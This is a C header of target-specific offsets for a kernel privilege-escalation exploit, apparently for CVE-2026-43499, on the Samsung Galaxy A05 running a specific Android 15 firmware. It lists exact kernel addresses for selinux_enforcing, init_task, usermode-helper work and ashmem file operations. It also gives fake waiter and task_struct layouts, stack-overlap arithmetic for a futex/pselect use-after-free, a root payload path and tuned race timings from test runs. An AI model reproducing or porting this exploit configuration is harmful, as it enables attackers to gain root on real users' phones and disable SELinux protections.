#ifndef OFFSET_H
#define OFFSET_H

/*
 * Samsung Galaxy A05 (SM-A055F, codename a05m, MTK mt6768)
 * Firmware A055FXXUJDZJ1 (XXV), Android 15, kernel
 * 6.6.127-android15-8-abA055FXXUJDZJ1-4k.
 *
 * All offsets derived from the exact JDZJ1 vmlinux (BTF + disassembly);
 * see local-patches/a05-port/patch/offsets.json for provenance.
 * Non-LEGACY rt_mutex_waiter (BTF size 0x70), android15-6.6 GKI family.
 */

#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define BUILD_VARIANT_LABEL "a05m-A055FXXUJDZJ1-app-physical-p0-oracle"
#define APP_PHYS_P0_ORACLE 1
#else
#define BUILD_VARIANT_LABEL "a05m-A055FXXUJDZJ1-root-umh"
#endif
#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT \
  "samsung/a05mxx/a05m:15/AP3A.240905.015.A2/A055FXXUJDZJ1:user/release-keys"
#endif

#define KIMAGE_TEXT_BASE 0xffffffc080000000ULL
#define P0_PAGE_OFFSET 0xffffff8000000000ULL
/* zoneinfo start_pfn 262144 * 4096; BL/lk DTB memory node 0x40000000. */
#define P0_PHYS_OFFSET 0x40000000ULL
/* vendor_boot v4 header kernel_addr @0x10 = 0x40080000 (delta 0x80000). */
#define P0_KERNEL_PHYS_LOAD 0x40080000ULL
#define SKB_DATA_DELTA (-0xe80LL)

/* /proc/slabinfo: mm_struct objsize 1280, 25 obj/slab, 8 pages/slab
 * (32768/1280 = 25). BTF sizeof(mm_struct) = 1216 (anon 1212 + flexible
 * cpu_bitmap[]) is NOT the slab object size; slab arithmetic needs 0x500. */
#define MM_STRUCT_SZ 0x500
#define MM_ORDER 3
/* BTF enum kmalloc_cache_type: NORMAL=0, DMA=0, RECLAIM=1, CGROUP=2, NR=3.
 * kmalloc_caches @0xffffffc08160b150, 336-byte symbol gap to size_index
 * => [3][13] pointers (312 B) fits, [4][13] (416 B) does not.
 * Overrides the common.h default of 4. */
#define KMALLOC_CGROUP_TYPE 2
#define KMALLOC_CACHE_TYPES 3

#define SLIDE_FAKE_WAITER_PRIO 0
#define SLIDE_WAITER_WAKE_STATE 0
#define SLIDE_LOCK_OWNER_VALUE 1ULL
#define SLIDE_USE_FAKE_TASK 1
#define SLIDE_TRACEFS_EVENT_ID 109
#define SLIDE_TRACEFS_WORKER_CALLER_OFF 0x000d4614ULL

/*
 * A05 pselect shift derivation (all frames from JDZJ1 disassembly):
 *
 * futex chain:  __arm64_sys_futex  0x70  (bl do_futex)
 *               do_futex            0x60  (bl futex_wait_requeue_pi)
 *               futex_wait_requeue_pi 0x1c0
 *               rt_mutex_waiter at fwrp sp + 0x90 (x2 arg of
 *               rt_mutex_wait_proxy_lock, x1 arg of
 *               rt_mutex_cleanup_proxy_lock; 0x70-byte zeroed slot).
 *               => stale waiter = entry_sp - (0x70+0x60+0x1c0) + 0x90
 *                              = entry_sp - 0x200.
 *
 * pselect chain: __arm64_sys_pselect6 0x90 (bl core_sys_select, direct)
 *               core_sys_select       0x1f0, stack buffer at core sp+0x80
 *               => stack_fds = entry_sp - (0x90+0x1f0) + 0x80
 *                         = entry_sp - 0x200.
 *
 * waiter == stack_fds => SLIDE_PSELECT_WORD_SHIFT = 0 (waiter qword 0
 * overlaps the first logical fd-set qword). Non-LEGACY waiter uses words
 * 0-13; nfds=320 => 5 words/set x 3 sets = 15-word array => SHIFT <= 1.
 * Matches every android15-6.6 non-LEGACY GKI target (psq/a36xq/essie/pa3q).
 */
#define SLIDE_PSELECT_WORD_SHIFT 0

#define SLIDE_P0_OFFSET_CANDIDATES \
  0x000000ULL, 0x010000ULL, 0x020000ULL, 0x030000ULL, \
  0x040000ULL, 0x050000ULL, 0x060000ULL, 0x070000ULL, \
  0x080000ULL, 0x090000ULL, 0x0a0000ULL, 0x0b0000ULL, \
  0x0c0000ULL, 0x0d0000ULL, 0x0e0000ULL, 0x0f0000ULL, \
  0x100000ULL, 0x110000ULL, 0x120000ULL, 0x130000ULL, \
  0x140000ULL, 0x150000ULL, 0x160000ULL, 0x170000ULL, \
  0x180000ULL, 0x190000ULL, 0x1a0000ULL, 0x1b0000ULL, \
  0x1c0000ULL, 0x1d0000ULL, 0x1e0000ULL, 0x1f0000ULL
#define SLIDE_MAX_ATTEMPTS 32
#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define ROUTE_WAIT_SECONDS 8
#define PSELECT_ENTER_DELAY_USEC 50000
#define SLIDE_PSELECT_TIMEOUT_NSEC 100000000L
#define SLIDE_KSNITCH_APPENDED_FUTEXES 2048
#define SLIDE_KSNITCH_REPEAT_MEASUREMENT 64
#define SLIDE_KSNITCH_AVERAGE 8
/*
 * Run 1-6 evidence: the P0 slot-0 window opens only when the consumer's
 * sched_setattr fires AFTER the writer child is blocked inside pselect6.
 * Uniform 20 ms (essie parity) lost 0/32 on A05; 30 ms won 1/2 (run 3);
 * 20/25 ms lost every sample. The table therefore spans 20-55 ms with 30 ms
 * doubled, giving each slot 8 independent delay samples per prepared page.
 * APP_PAYLOAD_ATTEMPT_DELAYS_USEC + APP_FOPS_ROUTE_USE_PSELECT_DELAY (essie
 * "fops-safe" parity) keep the fops route delay on the attempt-delay ladder.
 */
#define SLIDE_PHYSICAL_SLOT_DELAYS_USEC \
  30000, 25000, 35000, 30000, 40000, 20000, 45000, 55000
#define APP_PAYLOAD_ATTEMPT_DELAYS_USEC 25000, 20000, 30000, 50000
#define APP_FOPS_ROUTE_USE_PSELECT_DELAY 1
/*
 * Run19 diagnostic: FOPS-bank gate-target test. APP_FOPS_ORACLE_DIAG_ONLY
 * makes main.c prepare the pipe oracle and build the FOPS gate/probe bank
 * slots (util.c DIAG branch), then stop before misc_fops so the gate write
 * is read back through the pipe oracle (verify_p0_pipe_oracle_gate) instead
 * of the f_op-dependent configfs ARW. The two print macros below are only
 * referenced by the main.c DIAG banner: MIN=0 disables the FOPS candidate
 * index rejection (run18 geometry had no bound), and the delay is print-only
 * (the DIAG trigger reuses slide_trigger_physical_slot /
 * SLIDE_PHYSICAL_SLOT_DELAYS_USEC, whose first attempt is 30 ms = run14).
 */
#define APP_FOPS_ORACLE_DIAG_ONLY 1
#define APP_FOPS_MIN_OBJECT_INDEX 0
#define APP_FOPS_PSELECT_DELAY_USEC 30000
#define SLIDE_BANK_SLOTS 4
#define SLIDE_BANK_TASK_OFF 0x1000
#define SLIDE_BANK_TASK_STRIDE 0x1c0
#define SLIDE_BANK_LOCK_OFF 0x5200
#define SLIDE_BANK_SLOT_STRIDE 0x100
#define SLIDE_BANK_WAITER_OFF 0x40
#define P0_ORACLE_GATE_SLOT 0
#define P0_ORACLE_PROBE_SLOT 1
#define P0_ORACLE_GATE_RESTORE_SLOT 2
#define P0_ORACLE_PROBE_RESTORE_SLOT 3
/*
 * Run21 fallback (DIAG read-path self-test): SLIDE_GATE_DUMP reads through an
 * ashmem fd whose f_op is ashmem_fops, because APP_FOPS_ORACLE_DIAG_ONLY never
 * redirects ashmem_misc.fops (that write lives in the #else production branch,
 * util.c:1756-1758). A fresh fd therefore EOFs in ashmem_read_iter on
 * asma->size==0 and every dump read returns n=0. Emitting ONE extra rb-erase
 * bank write that redirects ashmem_misc.fops := fake_fops lets a freshly opened
 * fd pick up configfs_read_iter, so the dump can actually read the gate-target
 * word and report "landed". Slot 2 is unused under DIAG (the restore slots are
 * DATA_ALIAS-only), so reuse it here.
 */
#define P0_ORACLE_MISC_FOPS_SLOT P0_ORACLE_GATE_RESTORE_SLOT
#define P0_ORACLE_GATE_PAGE_OFF 0x0e80
/*
 * Run21 diagnostic: make the gate ring index a runtime value so one rebuild
 * can sweep all PIPE_OBJS_PER_SLAB rings via env SLIDE_GATE_OBJECT_INDEX
 * (default 1 = the value every repo target uses). All six use sites
 * (util.c:1631/1653/1722/1734/1738 and slide_app.c
 * prepare_p0_diag_gate_payload) are runtime arithmetic (idx *
 * PIPE_OBJECT_SIZE), so swapping the macro for an extern int follows every
 * site without forking repo .c files. Definition + constructor live in
 * slide_app.c (the only local overlay .c).
 */
extern int slide_gate_object_index;
#define P0_ORACLE_GATE_OBJECT_INDEX slide_gate_object_index
#define P0_ORACLE_PROBE_OFFSET 0x1f0000ULL
#define P0_FINGERPRINT_HEADER \
  "targets/a05m-A055FXXUJDZJ1/p0_fingerprint.h"
#endif

#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffff9000000000ULL
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END 0xffffff9000000000ULL
#define VMEMMAP_START 0xfffffffe00000000ULL

/* Exact A055FXXUJDZJ1 offsets. */
#define ASHMEM_MISC_FOPS_OFF 0x01f9c540ULL
#define ASHMEM_FOPS_OFF 0x012464a8ULL
#define ASHMEM_IOCTL_OFF 0x00c7ac80ULL
#define ASHMEM_COMPAT_IOCTL_OFF 0x00c7b338ULL
#define ASHMEM_MMAP_OFF 0x00c7b388ULL
#define ASHMEM_OPEN_OFF 0x00c7b5a4ULL
#define ASHMEM_RELEASE_OFF 0x00c7b628ULL
#define ASHMEM_SHOW_FDINFO_OFF 0x00c7b6b0ULL
#define CONFIGFS_READ_ITER_OFF 0x0046f740ULL
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x0046fbf8ULL
#define COPY_SPLICE_READ_OFF 0x002bc7b4ULL
#define NOOP_LLSEEK_OFF 0x003ac87cULL
#define INIT_TASK_OFF 0x01e3d140ULL
#define ROOT_TASK_GROUP_OFF 0x02038f80ULL
#define SELINUX_ENFORCING_OFF 0x0207b480ULL
#define KMALLOC_CACHES_OFF 0x0160b150ULL
#define ANON_PIPE_BUF_OPS_OFF 0x010be408ULL

#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER \
  (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)
#define ROOT_UMH_PATH "/data/local/tmp/cve-2026-43499-root"
#define CALL_USERMODEHELPER_EXEC_WORK_OFF 0x000cbfccULL
#define SYSTEM_UNBOUND_WQ_OFF 0x01e2ac60ULL
#define CALL_USERMODEHELPER_EXEC_WORK \
  (KIMAGE_TEXT_BASE + CALL_USERMODEHELPER_EXEC_WORK_OFF)
#define SYSTEM_UNBOUND_WQ (KIMAGE_TEXT_BASE + SYSTEM_UNBOUND_WQ_OFF)
#define ROOT_UMH_WORK_OFF 0x6000
#define ROOT_UMH_DATA_OFF 0x6200

#define SLIDE_NFULNL_LOGGER_NAME_OFF 0x0159b92cULL
#define SLIDE_NFULNL_LOGGER_OBJECT_OFF 0x01e32060ULL
#define SLIDE_RB_PARENT_TYPE_RESTORE 1ULL
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF 0x01f58d78ULL
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_SYSCTL_BOOTID_OFF 0x0211cf28ULL

#define SLIDE_NFULNL_LOGGER_NAME_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_NAME_OFF)
#define SLIDE_NFULNL_LOGGER_OBJECT_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OBJECT_OFF)
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

#define LOCK_OFF 0x2210
#define W0_OFF 0x2350
#define FOPS_OFF 0x2000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

/* A05 task_struct: usage/prio/normal_prio differ from psq/pa3q (0x40/
 * 0x84/0x8c) — BTF of the exact JDZJ1 build: 0x30/0x74/0x7c. The remaining
 * scheduling fields match the android15-6.6 GKI layout. */
#define FAKE_TASK_USAGE_OFF 0x30
#define FAKE_TASK_PRIO_OFF 0x74
#define FAKE_TASK_NORMAL_PRIO_OFF 0x7c
#define FAKE_TASK_TASK_GROUP_OFF 0x348
#define FAKE_TASK_PI_LOCK_OFF 0x90c
#define FAKE_TASK_PI_WAITERS_OFF 0x920
#define FAKE_TASK_PI_TOP_TASK_OFF 0x930
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x938

#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 80
#define CFG_BIN_BUFFER_OFF 88
#define CFG_BIN_BUFFER_SIZE_OFF 96
#define CFG_CB_MAX_SIZE_OFF 100

#define WQ_DFL_PWQ_OFF 0xb0
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60
#define POOL_WORKLIST_OFF 0x28
#define POOL_NR_IDLE_OFF 0x3c

#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18

#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x08
#define STRUCT_PAGE_TYPE_OFF 0x30

#define PIPE_BUFFER_SLOTS 32
#define PIPE_BUF_FLAG_CAN_MERGE 0x10

#define SIZEOF_FILE_OPERATIONS 0x108
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x48
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x68
#define FOPS_RELEASE_OFF 0x78
#define FOPS_SPLICE_READ_OFF 0xb8
#define FOPS_SHOW_FDINFO_OFF 0xd8

#endif